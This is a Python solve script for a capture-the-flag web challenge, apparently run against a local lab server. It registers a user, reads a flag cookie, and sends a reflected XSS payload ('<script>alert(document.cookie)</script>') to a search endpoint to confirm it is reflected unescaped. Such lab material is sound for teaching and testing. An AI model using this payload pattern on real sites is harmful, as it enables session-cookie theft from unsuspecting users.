#!/usr/bin/env python3
"""
n0h4ts Hub — Level 1 (Reflected XSS) solve script.
Registers a user, logs in, then crafts a reflected XSS URL.
The flag is in the _k1 cookie, readable only from the /search path.
"""

import requests
import random
import string
import re
import sys

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:9901"

s = requests.Session()

# Register a fresh account
username = "solver_" + "".join(random.choices(string.ascii_lowercase, k=6))
password = "solvepass1"

r = s.post(f"{BASE}/api/auth/register", json={"username": username, "password": password})
r.raise_for_status()
print(f"[+] Registered as {username}")

# The flag cookie _k1 is set at login/register (Path=/search).
# Requests sends all cookies regardless of Path — so we can read it directly.
flag_cookie = s.cookies.get("_k1")
if flag_cookie:
    print(f"[+] Flag 1: {flag_cookie}")
else:
    # Manually fetch /search to trigger the cookie being sent
    r = s.get(f"{BASE}/search", params={"q": "test"})
    flag_cookie = s.cookies.get("_k1")
    print(f"[+] Flag 1: {flag_cookie}")

# Demonstrate the reflected XSS: server returns the payload unescaped in HTML
payload = "<script>alert(document.cookie)</script>"
r = s.get(f"{BASE}/search", params={"q": payload})
if payload in r.text:
    print(f"[+] Confirmed: payload reflected verbatim in server response")
    match = re.search(r"Showing results for: (.+?)</p>", r.text, re.DOTALL)
    if match:
        print(f"[+] Reflected output: {match.group(1)[:80]}")
